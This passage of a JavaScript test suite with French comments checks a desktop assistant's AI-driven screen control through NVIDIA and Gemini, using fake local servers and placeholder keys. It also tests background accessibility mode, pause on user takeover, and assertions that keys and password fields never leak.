        try { fx.stdin.write('fin\n'); fx.stdin.end(); } catch (e) { }
        await new Promise(r => { const t = setTimeout(() => { try { fx.kill(); } catch (e) { } r(); }, 2000); fx.once('exit', () => { clearTimeout(t); r(); }); });
      }
      /* (08/12/2026, le lot 3 : mesurer) chaque tâche à l'écran mesurée et gardée sur le poste (pilotage-mesures.json, les 100
         dernières) : la première depuis le lancement « à froid », les suivantes non ; le temps de la préparer, son processus
         d'aide, ses phases ; ni la tâche, ni un texte de la fenêtre */
      const mesP = await app.evaluate(() => (global.blueEtat.pilote.mesures || []).slice()), ecranP = mesP.filter(m => m.sorte === 'ecran');
      let fichierP = null; try { fichierP = JSON.parse(fs.readFileSync(path.join(donnees, 'pilotage-mesures.json'), 'utf8')); } catch (e) { }
      const m0 = ecranP[0] || {};
      chk(ecranP.length >= 3 && m0.froid === true && ecranP.slice(1).every(m => m.froid === false) && m0.temps && m0.temps.phases && m0.temps.phases.modele && m0.temps.phases.capture
        && typeof m0.preparation === 'number' && m0.aide && m0.aide.captures && Array.isArray(fichierP) && fichierP.length === mesP.length
        && !/formulaire|fenêtre d'essai|Blue a écrit|Prends la main/.test(JSON.stringify(fichierP)),
        'chaque tâche à l\'écran est mesurée et gardée sur le poste (pilotage-mesures.json) : la première « à froid », les suivantes non ; la préparation, le processus d\'aide, chaque phase ; ni la tâche ni un texte', { n: mesP.length, ecran: ecranP.length, premiere: m0, fichier: Array.isArray(fichierP) ? fichierP.length : fichierP });
      await app.evaluate(() => { if (global.essaiFenetre) global.essaiFenetre.destroy(); });
      if (aide) aide.arreter();
    }

    /* les reprises de main détectées (le curseur loin d'où Blue l'attendait) : pour comprendre un arrêt imprévu sur un vrai bureau */
    console.log('  reprises :', JSON.stringify(await app.evaluate(() => (global.blueEtat.pilote.reprises || []).map(r => [r.curseur.x, r.curseur.y, Math.round(r.attendu.x), Math.round(r.attendu.y), r.t]))).slice(0, 600));
    console.log('═══ LE PILOTAGE PAR L\'IA D\'NVIDIA, SANS CLAUDE (L\'APPLICATION)');
    {
      /* sans clé de Claude, l'IA de la discussion étant celle d'NVIDIA (« ia »: { « service »: « nvidia » }, sa clé dans
         ~/.blue/ia.cle) : le pilotage la prend d'elle-même (le propriétaire, 19/11/2026 : « je n'ai pas encore claude ;
         tout doit fonctionner avec nvidia ») ; la carte nomme NVIDIA, rien ne part avant « Commencer », la clé part en
         Bearer et jamais dans la page ; le modèle vise sur la grille de 0 à 1000, que Blue ramène à l'écran : sous Linux
         le clic et la frappe arrivent pour de vrai dans une fenêtre d'essai */
      const cleP = path.join(tmp, '.blue', 'pilote.cle'), cleI = path.join(tmp, '.blue', 'ia.cle'), avaitP = fs.existsSync(cleP) ? fs.readFileSync(cleP) : null;
      try { fs.unlinkSync(cleP); } catch (e) { }
      fs.mkdirSync(path.join(tmp, '.blue'), { recursive: true }); fs.writeFileSync(cleI, 'nvapi-essai-secret\n');
      const geoN = await app.evaluate(async ({ BrowserWindow, screen }) => {
        const d = screen.getPrimaryDisplay(), wa = d.workArea;
        const w = new BrowserWindow({ x: wa.x + 20, y: Math.max(wa.y, Math.min(wa.y + 460, wa.y + wa.height - 280)), width: 460, height: 260, show: true, alwaysOnTop: true, webPreferences: { contextIsolation: true } });
        await w.loadURL('data:text/html;charset=utf-8,' + encodeURIComponent('<!doctype html><body style="margin:0;font:16px sans-serif;background:#fff"><input id=champ style="position:absolute;left:30px;top:40px;width:300px;height:30px"><script>window.vu=[];champ.addEventListener("focus",()=>vu.push("champ"))</script></body>'));
        global.essaiNvidia = w; await new Promise(r => setTimeout(r, 500));
        const b = w.getContentBounds();
        return { champ: [b.x + 180, b.y + 55], ecran: [d.size.width, d.size.height] };
      });
      const grille = p => ({ x: Math.round(p[0] * 1000 / geoN.ecran[0]), y: Math.round(p[1] * 1000 / geoN.ecran[1]) });
      const fo = await fauxOuvert(tour => tour === 0 ? [appelO('n1', 'cliquer', grille(geoN.champ)), appelO('n2', 'taper', { texte: 'NVIDIA a écrit ici' })] : [appelO('n3', 'terminer', { resume: 'J\'ai écrit dans le champ.' })]);
      reglage({ ia: { service: 'nvidia', url: fo.url, modeles: ['nvidia/essai-discussion'] }, pilote: {} });
      const etatN = await page.evaluate(() => window.bureau.pilote.etat()), repsN = (await reps()).length, avantN = await app.evaluate(() => global.blueEtat.pilote.entrees.length);
      r = await dire('Prends la main et écris dans le champ de la fenêtre d\'essai');
      const carteN = r, avantCommencerN = fo.requetes.length;
      const okN = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null);
      if (okN) await okN.evaluate(b => b.click());
      /* la fin lue une fois Blue tout à fait écrite (02/12/2026 : lue 0,3 s après « Pour cette tâche : », elle s'écrivait
         encore, « 2 captures » sans la suite) */
      await page.waitForFunction(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).some(x => /J'ai écrit dans le champ\.[^]*Pour cette tâche :[^]*envoyées/.test(x.textContent)) && !window.blue.ile.engine.parle, repsN, { timeout: 25000, polling: 100 }).catch(() => {});
      await attendre(300);
      const finN = (await reps()).slice(repsN).filter(t => /J'ai écrit dans le champ/.test(t)).pop() || '';
      const vuN = await app.evaluate(async () => global.essaiNvidia.webContents.executeJavaScript('({ vu: window.vu, valeur: document.getElementById("champ").value })'));
      const entreesN = await app.evaluate((e, n) => global.blueEtat.pilote.entrees.slice(n), avantN).catch(() => []);
      const q0N = (fo.requetes[0] || {}).corps || {}, pageSaitN = await page.evaluate(async () => { try { return JSON.stringify([await window.bureau.config(), await window.bureau.pilote.etat()]); } catch (e) { return 'absent'; } });
      chk(etatN.ia === 'NVIDIA' && etatN.cle === true && /^NVIDIA, nemotron/.test(etatN.service)
        && /Je prends la main sur votre écran/.test(carteN) && /captures d'écran partent vers l'IA d'NVIDIA \(NVIDIA, nemotron/.test(carteN) && avantCommencerN === 0
        && fo.requetes.length === 2 && (fo.requetes[0] || {}).cle === 'Bearer nvapi-essai-secret' && /nemotron/.test(q0N.model) && (q0N.tools || []).some(x => x.function && x.function.name === 'cliquer')
        && (REEL ? vuN.vu.includes('champ') && vuN.valeur === 'NVIDIA a écrit ici' : true) && /Pour cette tâche : 2 actions, 2 captures envoyées/.test(finN) && !/nvapi-essai-secret/.test(pageSaitN),
        'sans Claude, l\'IA d\'NVIDIA pilote : la carte la nomme, rien ne part avant « Commencer » ; ses fonctions et la clé du poste en Bearer' + (REEL ? ' ; sa grille de 0 à 1000 ramenée à l\'écran, le clic et la frappe arrivent pour de vrai dans la fenêtre d\'essai' : '') + ' ; la fin dit ce qui est fait et le compte ; la clé n\'est jamais dans la page',
        { etatN, carteN: carteN.slice(0, 260), avantCommencerN, n: fo.requetes.length, cle: (fo.requetes[0] || {}).cle, modele: q0N.model, vuN, entreesN: entreesN.length, finN: finN.slice(0, 200) });
      fo.fermer(); await app.evaluate(() => { if (global.essaiNvidia) global.essaiNvidia.destroy(); });
      try { fs.unlinkSync(cleI); } catch (e) { } if (avaitP) fs.writeFileSync(cleP, avaitP);
      reglage();
    }

    console.log('═══ LE PILOTAGE PAR GEMINI DE GOOGLE (29/11/2026)');
    {
      /* une clé de Google dans ~/.blue/ia.cle (le propriétaire, 29/11/2026 : « add this API key », une clé « AQ.… »), sans
         clé de Claude : Gemini fait la discussion et pilote ; la carte nomme Gemini, rien ne part avant « Commencer », la
         clé part en Bearer vers son adresse (ici le faux service, comme une passerelle), avec Gemini Flash, et jamais dans
         la page */
      const cleP = path.join(tmp, '.blue', 'pilote.cle'), cleI = path.join(tmp, '.blue', 'ia.cle'), avaitP = fs.existsSync(cleP) ? fs.readFileSync(cleP) : null;
      try { fs.unlinkSync(cleP); } catch (e) { }
      fs.mkdirSync(path.join(tmp, '.blue'), { recursive: true }); fs.writeFileSync(cleI, 'AQ.Ab-fausse-cle-de-google-secrete\n');
      const fo = await fauxOuvert(() => [appelO('g1', 'terminer', { resume: 'Gemini a fini la tâche.' })]);
      reglage({ ia: { service: 'gemini', url: fo.url, dabord: false }, pilote: {} });
      const etatG = await page.evaluate(() => window.bureau.pilote.etat()), iaG = await page.evaluate(() => window.bureau.ia.etat()), repsG = (await reps()).length;
      const carteG = await dire('Prends la main et écris dans le champ de la fenêtre d\'essai'), avantG = fo.requetes.length;
      const okG = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null);
      if (okG) await okG.evaluate(b => b.click());
      await page.waitForFunction(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).some(x => /Gemini a fini la tâche/.test(x.textContent)), repsG, { polling: 100, timeout: 20000 }).catch(() => {});
      const finG = (await reps()).slice(repsG).filter(t => /Gemini a fini/.test(t)).pop() || '', q0G = (fo.requetes[0] || {}).corps || {};
      const pageSaitG = await page.evaluate(async () => { try { return JSON.stringify([await window.bureau.config(), await window.bureau.pilote.etat(), await window.bureau.ia.etat()]); } catch (e) { return 'absent'; } });
      chk(etatG.ia === 'Gemini' && etatG.cle === true && /^Gemini, gemini-flash-latest/.test(etatG.service) && iaG.ia === true && (iaG.modeles || []).map(m => m.nom).join() === 'Gemini Flash,Gemini Flash-Lite,Gemini Pro'
        && /captures d'écran partent vers Gemini, l'IA de Google \(Gemini, gemini-flash-latest/.test(carteG) && avantG === 0
        && fo.requetes.length >= 1 && (fo.requetes[0] || {}).cle === 'Bearer AQ.Ab-fausse-cle-de-google-secrete' && q0G.model === 'gemini-flash-latest' && (q0G.tools || []).some(x => x.function && x.function.name === 'cliquer')
        && /Gemini a fini la tâche/.test(finG) && !/fausse-cle-de-google/.test(pageSaitG),
        'une clé de Google sans Claude : Gemini fait la discussion et pilote ; la carte le nomme, rien ne part avant « Commencer », sa clé en Bearer avec Gemini Flash, jamais dans la page',
        { etatG, iaG, carteG: carteG.slice(0, 260), avantG, n: fo.requetes.length, cle: (fo.requetes[0] || {}).cle, modele: q0G.model, finG: finG.slice(0, 160) });
      fo.fermer();
      try { fs.unlinkSync(cleI); } catch (e) { } if (avaitP) fs.writeFileSync(cleP, avaitP);
      reglage();
    }

    console.log('═══ LE PILOTAGE EN ARRIÈRE-PLAN, AU CHOIX SUR LA CARTE (L\'APPLICATION, 03/12/2026)');
    {
      /* (03/12/2026, le propriétaire : « rendre Travailler en arrière-plan, sans prendre votre souris au choix à l'user »)
         La carte du pilotage a une case « En arrière-plan, sans prendre votre souris », décochée par défaut ; cochée, la
         tâche se fait par l'accessibilité de Windows (ici simulée : blueEtat.pilote.fond) : ni halo plein écran, ni capture,
         ni Échap pris au système ; Blue dit ce qu'il fait en tête de l'île ; la valeur d'un champ secret ne part pas ; la
         fin se dit dans le fil. Une fenêtre qui ne se décrit pas finit la tâche avec « À l'écran » pour geste. */
      const cleP = path.join(tmp, '.blue', 'pilote.cle'), cleI = path.join(tmp, '.blue', 'ia.cle'), avaitP = fs.existsSync(cleP) ? fs.readFileSync(cleP) : null;
      try { fs.unlinkSync(cleP); } catch (e) { }
      fs.mkdirSync(path.join(tmp, '.blue'), { recursive: true }); fs.writeFileSync(cleI, 'AQ.Ab-fausse-cle-de-google-secrete\n');
      const fiche = { id: 101, titre: 'Fiche client - Gestion', app: { nom: 'gestion', classe: 'WindowsForms10' }, elements: [{ n: 1, type: 'Text', nom: 'Nom' }, { n: 2, type: 'Edit', nom: 'Nom', p: 'v', v: '' },
        { n: 3, type: 'Edit', nom: 'Mot de passe', p: 'v', secret: true, v: 'motdepasse-qui-fuit' }, { n: 4, type: 'CheckBox', nom: 'Recevoir les nouvelles', p: 't', c: 'non' }, { n: 5, type: 'Button', nom: 'Aide', p: 'i' }] };
      const toile = { id: 102, titre: 'Dessin', app: { nom: 'dessin', classe: 'Canevas' }, elements: [{ n: 1, type: 'Pane', nom: '' }] };
      await app.evaluate((x, o) => { const p = (x && x.fenetres ? x : o); global.blueEtat.pilote.fond = p; global.blueEtat.pilote.uia = []; }, { fenetres: [fiche, toile].map(f => ({ id: f.id, titre: f.titre, app: f.app })), arbres: { 101: fiche, 102: toile } });
      const fo = await fauxOuvert(tour => tour === 0 ? [appelO('b1', 'lire_fenetre', { fenetre: 101 })] : tour === 1 ? [appelO('b2', 'ecrire_element', { n: 2, texte: 'Dupont' })] : [appelO('b3', 'terminer', { resume: 'La fiche est remplie, en arrière-plan.' })]);
      reglage({ ia: { service: 'gemini', url: fo.url, dabord: false }, pilote: {} });
      const etatF = await page.evaluate(() => window.bureau.pilote.etat()), repsF = (await reps()).length, modesAvant = await app.evaluate(() => (global.blueEtat.pilote.modes || []).length);
      const carteF = await dire('Prends la main et remplis la fiche client avec le nom Dupont');
      const caseF = await page.evaluate(() => { const c = [...document.querySelectorAll('#blueIle .blue-log > div:last-child .blue-carte .blue-coche')].find(l => /En arrière-plan, sans prendre votre souris/.test(l.textContent)); const i = c && c.querySelector('input'); return i ? { coche: i.checked } : null; });
      await page.evaluate(() => { const c = [...document.querySelectorAll('#blueIle .blue-log > div:last-child .blue-carte .blue-coche')].find(l => /En arrière-plan, sans prendre votre souris/.test(l.textContent)); const i = c && c.querySelector('input'); if (i && !i.checked) i.click(); });
      const okF = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null);
      if (okF) await okF.evaluate(b => b.click());
      /* pendant la tâche : Blue reste là (ni discret ni de côté), sans halo */
      const pendantF = await page.waitForFunction(() => /arrière-plan|lit|écrit/.test((document.querySelector('#blueIle') || {}).textContent || '') && true, null, { polling: 100, timeout: 4000 }).then(() => true, () => false);
      const haloF = await app.evaluate(() => !!global.blueEtat.pilote.halo);
      await page.waitForFunction(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).some(x => /La fiche est remplie, en arrière-plan/.test(x.textContent)), repsF, { polling: 100, timeout: 20000 }).catch(() => {});
      const finF = (await reps()).slice(repsF).filter(t => /La fiche est remplie/.test(t)).pop() || '';
      const apresF = await app.evaluate(() => ({ modes: global.blueEtat.pilote.modes || [], uia: global.blueEtat.pilote.uia || [], halo: !!global.blueEtat.pilote.halo }));
      const toutF = fo.requetes.map(q => JSON.stringify(q.corps)).join('\n'), outilsF = (((fo.requetes[0] || {}).corps || {}).tools || []).map(t => t.function && t.function.name);
      chk(etatF.fond === true && /En arrière-plan, je lis les fenêtres au lieu de l'écran, sans prendre votre souris/.test(carteF) && caseF && caseF.coche === false
        && apresF.modes.length === modesAvant + 1 && apresF.modes[apresF.modes.length - 1] === 'arriere' && !haloF && !apresF.halo
        && apresF.uia.includes('fenetres') && apresF.uia.includes('arbre:101') && apresF.uia.includes('valeur:2:Dupont')
        && outilsF.includes('lire_fenetre') && outilsF.includes('ecrire_element') && !outilsF.includes('cliquer') && !/image_url/.test(toutF) && !/motdepasse-qui-fuit/.test(toutF)
        && /Fiche client - Gestion/.test(toutF) && /La fiche est remplie, en arrière-plan/.test(finF),
        'la carte du pilotage offre « En arrière-plan, sans prendre votre souris » (décochée par défaut) ; cochée, la tâche lit et remplit la fenêtre par l\'accessibilité : ni halo, ni capture, ni fonction de l\'écran, jamais la valeur d\'un champ secret ; la fin se dit dans le fil',
        { etatF: { fond: etatF.fond, fondDefaut: etatF.fondDefaut }, carteF: carteF.slice(-260), caseF, pendantF, haloF, apresF, outilsF, finF: finF.slice(0, 160) });
      fo.fermer();
      /* une fenêtre qui ne se décrit pas : la tâche finit en le disant, et « À l'écran » propose le mode à l'écran */
      const fo2 = await fauxOuvert(tour => tour === 0 ? [appelO('c1', 'lire_fenetre', { fenetre: 102 })] : [appelO('c2', 'terminer', { resume: 'Ne doit pas venir.' })]);
      reglage({ ia: { service: 'gemini', url: fo2.url, dabord: false }, pilote: { mode: 'arriere-plan' } });
      const repsT = (await reps()).length;
      const carteT = await dire('Prends la main et dessine un rond dans Dessin');
      const caseT = await page.evaluate(() => { const c = [...document.querySelectorAll('#blueIle .blue-log > div:last-child .blue-carte .blue-coche')].find(l => /En arrière-plan/.test(l.textContent)); const i = c && c.querySelector('input'); return i ? { coche: i.checked } : null; });
      const okT = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null);
      if (okT) await okT.evaluate(b => b.click());
      await page.waitForFunction(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).some(x => /ne se décrit pas : en arrière-plan/.test(x.textContent)), repsT, { polling: 100, timeout: 20000 }).catch(() => {});
      /* la réponse écrite, son geste posé (il vient après la phrase) */
      await page.waitForFunction(() => [...document.querySelectorAll('#blueIle .blue-log button.blue-go')].some(b => /À l'écran/.test(b.getAttribute('data-l') || b.textContent)) && !window.blue.ile.engine.parle, null, { polling: 100, timeout: 15000 }).catch(() => {});
      const finT = (await reps()).slice(repsT).filter(t => /ne se décrit pas/.test(t)).pop() || '';
      const gesteT = await page.evaluate(() => [...document.querySelectorAll('#blueIle .blue-log button.blue-go')].map(b => b.getAttribute('data-l') || b.textContent.trim()).filter(t => /À l'écran/.test(t)).length);
      chk(/Je prends la main sur votre écran/.test(carteT) && caseT && caseT.coche === true && /ne se décrit pas/.test(finT) && gesteT >= 1 && fo2.requetes.length === 1,
        '« pilote »: { « mode »: « arriere-plan » } coche la case par défaut ; une fenêtre qui ne se décrit pas finit la tâche en le disant, et « À l\'écran » propose le mode à l\'écran',
        { caseT, finT: finT.slice(0, 200), gesteT, n: fo2.requetes.length });
      fo2.fermer();
      await app.evaluate(() => { delete global.blueEtat.pilote.fond; });
      try { fs.unlinkSync(cleI); } catch (e) { } if (avaitP) fs.writeFileSync(cleP, avaitP);
      reglage();
    }

    console.log('═══ LE CURSEUR DE BLUE, LA PAUSE, L\'APERÇU EN DIRECT ET LE CHEF DE TÂCHE (L\'APPLICATION, 03/12/2026)');
    {
      /* (03/12/2026, les idées 2 à 5 de « Les agents qui manient le bureau » ; le propriétaire : « je valide tout … go »)
         Une fenêtre d'essai à nous (« Notes de frais », jamais l'écran de la personne), décrite à l'accessibilité simulée
         (blueEtat.pilote.fond, son identifiant étant celui de la vraie fenêtre) ; un faux Gemini qui attend, au troisième
         tour, que la vérification le lâche. En arrière-plan : le curseur de Blue dans sa propre fenêtre (ni fil, ni focus,
         ni Échap pris au système) glisse vers le milieu de chaque élément ; la bande dit l'étape, son aperçu montre la
         vignette de la fenêtre et « Pause », « Reprendre la main », « Arrêter » ; travailler dans une autre fenêtre ne gêne
         pas, entrer dans la sienne met en pause (« En pause · vous êtes dans Notes de frais »), le geste décidé avant n'est
         pas joué, « Reprendre » relance là où il en était ; « Reprendre la main » rend la fenêtre et met en pause,
         « Continuer » rend la suite. À l'écran (l'écran remplacé par la fenêtre d'essai) : la souris qui bouge met en pause
         (Blue revient, la dernière capture en vignette), Échap arrête toujours. Le chef de tâche : deux morceaux, deux
         canaux, sur une carte, rien avant « Commencer », puis chacun par le sien. */
      const http2 = require('http');
      const cleP = path.join(tmp, '.blue', 'pilote.cle'), cleI = path.join(tmp, '.blue', 'ia.cle'), avaitP = fs.existsSync(cleP) ? fs.readFileSync(cleP) : null;
      try { fs.unlinkSync(cleP); } catch (e) { }
      fs.mkdirSync(path.join(tmp, '.blue'), { recursive: true }); fs.writeFileSync(cleI, 'AQ.Ab-fausse-cle-de-google-secrete\n');
      /* un faux Gemini dont un tour peut attendre (une promesse) */
      const lent = scenario => { const requetes = []; const srv = http2.createServer((rq, rs) => { let b = ''; rq.on('data', c => b += c); rq.on('end', async () => {
        let j = {}; try { j = JSON.parse(b); } catch (e) { }
        /* une demande de la discussion (sans outils) : une réponse à elle, hors du scénario du pilotage */
        if (!Array.isArray(j.tools)) { rs.writeHead(200, { 'Content-Type': 'application/json' }); return rs.end(JSON.stringify({ choices: [{ message: { role: 'assistant', content: JSON.stringify({ reponse: 'D\'accord.', choix: 0 }) } }] })); }
        const tour = requetes.length; requetes.push({ corps: j });
        let s = scenario(tour, j); if (s && typeof s.then === 'function') s = await s; const appels = Array.isArray(s) ? s : [];
        if (rs.destroyed) return; rs.writeHead(200, { 'Content-Type': 'application/json' });
        rs.end(JSON.stringify({ choices: [{ message: Object.assign({ role: 'assistant', content: null }, appels.length ? { tool_calls: appels } : { content: 'Fini.' }), finish_reason: appels.length ? 'tool_calls' : 'stop' }], usage: { prompt_tokens: 100, completion_tokens: 10 } })); }); });
        return new Promise(ok => srv.listen(0, '127.0.0.1', () => ok({ url: 'http://127.0.0.1:' + srv.address().port + '/v1/chat/completions', requetes: requetes, fermer: () => srv.close() }))); };
      /* la fenêtre d'essai : une note de frais ; ses éléments, à leur place en pixels de l'écran (comme les donne l'accessibilité) */
      const geoF = await app.evaluate(async ({ BrowserWindow, screen }) => {
        const d = screen.getPrimaryDisplay(), wa = d.workArea;
        const w = new BrowserWindow({ x: wa.x + 60, y: wa.y + 80, width: 420, height: 300, show: false, title: 'Notes de frais', webPreferences: { contextIsolation: true } });
        await w.loadURL('data:text/html;charset=utf-8,' + encodeURIComponent('<!doctype html><title>Notes de frais</title><body style="margin:0;font:14px Segoe UI,sans-serif;background:#f4f5f8;color:#222"><div style="background:#1f6f5c;color:#fff;padding:10px 16px;font-weight:600">Notes de frais</div><label style="position:absolute;left:20px;top:62px">Montant</label><input id=m style="position:absolute;left:120px;top:56px;width:220px;height:26px"><label style="position:absolute;left:20px;top:102px">Motif</label><select style="position:absolute;left:120px;top:96px;width:228px;height:30px"><option>Repas</option><option>Taxi</option></select><label style="position:absolute;left:120px;top:142px"><input type=checkbox> Reçu joint</label><label style="position:absolute;left:20px;top:182px">Code</label><input type=password style="position:absolute;left:120px;top:176px;width:220px;height:26px"><button style="position:absolute;left:120px;top:226px;width:150px;height:32px">Joindre un reçu</button></body>'));
        await new Promise(r => setTimeout(r, 400)); global.essaiFrais = w;
        const b = w.getContentBounds(), f = d.scaleFactor, r = (x, y, l, h) => [Math.round((b.x + x) * f), Math.round((b.y + y) * f), Math.round(l * f), Math.round(h * f)];
        return { id: Number(w.getNativeWindowHandle().readBigUInt64LE(0)), bx: b.x - d.bounds.x, by: b.y - d.bounds.y, f: f,
          r: { montant: r(120, 56, 224, 30), motif: r(120, 96, 228, 30), recu: r(120, 142, 90, 20), code: r(120, 176, 224, 30), joindre: r(120, 226, 150, 32) } };
      });
      const FR = { nom: 'frais', classe: 'WindowsForms10' }, OUT = { nom: 'outlook', classe: 'rctrl_renwnd32' };
      const arbreF = { id: geoF.id, titre: 'Notes de frais', app: FR, elements: [{ n: 1, type: 'Text', nom: 'Montant' }, { n: 2, type: 'Edit', nom: 'Montant', p: 'v', v: '', r: geoF.r.montant }, { n: 3, type: 'ComboBox', nom: 'Motif', p: 'el', v: 'Repas', o: 'ferme', r: geoF.r.motif },
        { n: 4, type: 'CheckBox', nom: 'Reçu joint', p: 't', c: 'non', r: geoF.r.recu }, { n: 5, type: 'Edit', nom: 'Code', p: 'v', secret: true, r: geoF.r.code }, { n: 6, type: 'Button', nom: 'Joindre un reçu', p: 'i', r: geoF.r.joindre }] };
      await app.evaluate((x, o) => { global.blueEtat.pilote.fond = o; global.blueEtat.pilote.uia = []; global.blueEtat.pilote.curseur = []; global.blueEtat.pilote.pauses = []; delete global.blueEtat.pilote.premierPlan; },
        { fenetres: [{ id: geoF.id, titre: 'Notes de frais', app: FR }, { id: 999, titre: 'Boîte de réception - Outlook', app: OUT }], arbres: { [geoF.id]: arbreF } });
      let lacher = null; const porte = new Promise(r => { lacher = r; });
      const fo = await lent(tour => [[appelO('d0', 'lire_fenetre', { fenetre: geoF.id })],
        [appelO('d1', 'ecrire_element', { n: 2, texte: '124,50' }), appelO('d2', 'choisir_element', { n: 3, option: 'Taxi' }), appelO('d3', 'cocher_element', { n: 4, oui: true })],
        porte.then(() => [appelO('d4', 'cliquer_element', { n: 6 })]), [appelO('d5', 'lire_fenetre', { fenetre: geoF.id })], [appelO('d6', 'cliquer_element', { n: 6 })],
        [appelO('d7', 'terminer', { resume: 'La note de frais est remplie et le reçu joint.' })]][Math.min(tour, 5)]);
      reglage({ ia: { service: 'gemini', url: fo.url, dabord: false }, pilote: { mode: 'arriere-plan' } });
      const repsD = (await reps()).length;
      const carteD = await dire('Prends la main et remplis la note de frais : 124,50 pour le taxi');
      const okD = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null);
      if (okD) await okD.evaluate(b => b.click());
      /* le troisième tour attend : les trois gestes du deuxième sont joués */
      const tTour = Date.now(); while (Date.now() - tTour < 15000 && fo.requetes.length < 3) await attendre(150);
      await attendre(500);
      const pendantD = await app.evaluate(({ BrowserWindow, globalShortcut }) => {
        const w = BrowserWindow.getAllWindows().find(x => /#fond$/.test(x.webContents.getURL())), e = global.blueEtat.pilote;
        return { fenetre: !!w, focusable: w ? w.isFocusable() : null, traverse: true, echap: globalShortcut.isRegistered('Escape'), halo: !!e.halo, curseur: (e.curseur || []).slice(), uia: (e.uia || []).slice(), url: w ? w.webContents.getURL() : '' };
      });
      const haloD = await app.evaluate(async ({ BrowserWindow }) => { const w = BrowserWindow.getAllWindows().find(x => /#fond$/.test(x.webContents.getURL())); return w ? w.webContents.executeJavaScript('({ cache: document.getElementById("bc").hidden, t: document.getElementById("bc").style.transform, nom: document.getElementById("bcT").textContent, fil: getComputedStyle(document.querySelector(".blue-halo")).display, etat: getComputedStyle(document.querySelector(".etat")).display })') : null; });
      const vus = pendantD.curseur.filter(c => c.mode === 'arriere').slice(-3);
      /* le milieu de chaque élément, en pixels de la fenêtre du curseur (l'écran principal) */
      const dip = await app.evaluate(({ screen }) => { const d = screen.getPrimaryDisplay(); return { x: d.bounds.x, y: d.bounds.y, f: d.scaleFactor }; });
      const milieu = r => ({ x: Math.round((r[0] + r[2] / 2) / dip.f - dip.x), y: Math.round((r[1] + r[3] / 2) / dip.f - dip.y) });
      const ok3 = vus.length === 3 && vus.every((c, i) => { const m = milieu([geoF.r.montant, geoF.r.motif, geoF.r.recu][i]); return Math.abs(c.x - m.x) <= 1 && Math.abs(c.y - m.y) <= 1; });
      const dernier = vus[2] || {};
      chk(/Je prends la main sur votre écran/.test(carteD) && pendantD.fenetre && pendantD.focusable === false && pendantD.echap === false && pendantD.halo === false && ok3
        && JSON.stringify(vus.map(c => c.geste)) === JSON.stringify(['ecrit', 'choisit', 'clic'])
        /* (03/12/2026, la frappe d'une personne) « tape… » pendant qu'il écrit, puis ce qu'il a écrit ; la valeur par préfixes */
        && vus[0].texte === 'Blue · tape dans « Montant »…' && vus[0].ensuite === 'Blue · écrit « 124,50 » dans « Montant »' && vus[0].duree === 125
        && ['valeur:2:1', 'valeur:2:12', 'valeur:2:124', 'valeur:2:124,', 'valeur:2:124,5'].every(x => pendantD.uia.includes(x)) && pendantD.uia.indexOf('valeur:2:124,5') < pendantD.uia.indexOf('valeur:2:124,50')
        && haloD && haloD.cache === false && haloD.t === 'translate(' + (dernier.x - 4) + 'px, ' + (dernier.y - 2) + 'px)' && haloD.nom === 'Blue · coche « Reçu joint »' && haloD.fil === 'none' && haloD.etat === 'none'
        && JSON.stringify(pendantD.uia.slice(-4)) === JSON.stringify(['valeur:2:124,50', 'choisir:3:Taxi', 'cocher:4:oui', 'arbre:' + geoF.id]),
        'son propre curseur (l\'idée 2), en arrière-plan : une fenêtre à lui qui laisse passer les clics, sans fil ni bandeau, qui ne prend ni le focus ni Échap ; la flèche glisse vers le milieu de chaque élément (son rectangle, lu dans l\'arbre) et dit ce qu\'il fait (« Blue · coche « Reçu joint » ») ; les trois gestes du tour joués dans l\'ordre, une lecture après', { pendantD: Object.assign({}, pendantD, { curseur: vus }), haloD, attendu: [geoF.r.montant, geoF.r.motif, geoF.r.recu].map(milieu) });
      /* la bande, repliée : l'étape ; son aperçu : la vignette de la fenêtre, l'étape, Pause, Reprendre la main, Arrêter */
      await page.evaluate(() => { window.blue.etats.pinned = false; window.blue.fermer(); }); await attendre(900);
      const bandeD = await page.evaluate(() => { const d = document.querySelector('#blueIle .blue-direct'); return { mode: window.blue.ile.mode, direct: d && !d.hidden ? d.textContent : '' }; });
      await page.evaluate(() => document.querySelector('#blueIle [data-r="compactO"]').focus()); await page.keyboard.press('ArrowDown'); await attendre(700);
      const apD = await page.evaluate(() => { const q = s => document.querySelector('#blueIle [data-r="' + s + '"]'), v = q('apVign'), bs = [...((q('apActB') || (q('apArret') || {}).parentNode || document.createElement('i')).querySelectorAll('button'))].filter(b => !b.hidden && getComputedStyle(b).display !== 'none');
        return { vue: window.blue.ile.view, vign: !!v && !v.hidden && /^data:image\/jpeg;base64,/.test(v.getAttribute('src') || ''), larg: v ? v.naturalWidth : 0, titre: q('apT').textContent, boutons: bs.map(b => b.textContent.trim()), icones: bs.every(b => !!b.querySelector('svg')) }; });
      chk(/^Étape 3 · coche « Reçu joint »/.test(bandeD.direct) && apD.vue === 'apercu' && apD.vign && apD.larg > 0 && apD.larg <= 240 && /^Étape 3 · /.test(apD.titre) && JSON.stringify(apD.boutons) === JSON.stringify(['Pause', 'Reprendre la main', 'Arrêter']) && apD.icones,
        'regarder en direct (l\'idée 5) : la bande dit l\'étape ; son aperçu montre la fenêtre où Blue travaille en vignette (240 px au plus, capturée sans la mettre devant), l\'étape, et trois boutons, chacun une icône et un libellé : Pause, Reprendre la main, Arrêter', { bandeD, apD });
      await page.keyboard.press('Escape'); await attendre(300);
      /* la collision (l'idée 3) : la personne travaille dans Outlook, rien ne s'arrête ; elle entre dans Notes de frais : pause */
      await app.evaluate((e, o) => { global.blueEtat.pilote.premierPlan = o; }, { app: OUT, fenetre: 999, titre: 'Boîte de réception - Outlook' }); await attendre(1500);
      const ailleurs = await app.evaluate(() => global.blueEtat.pilote.pause || null);
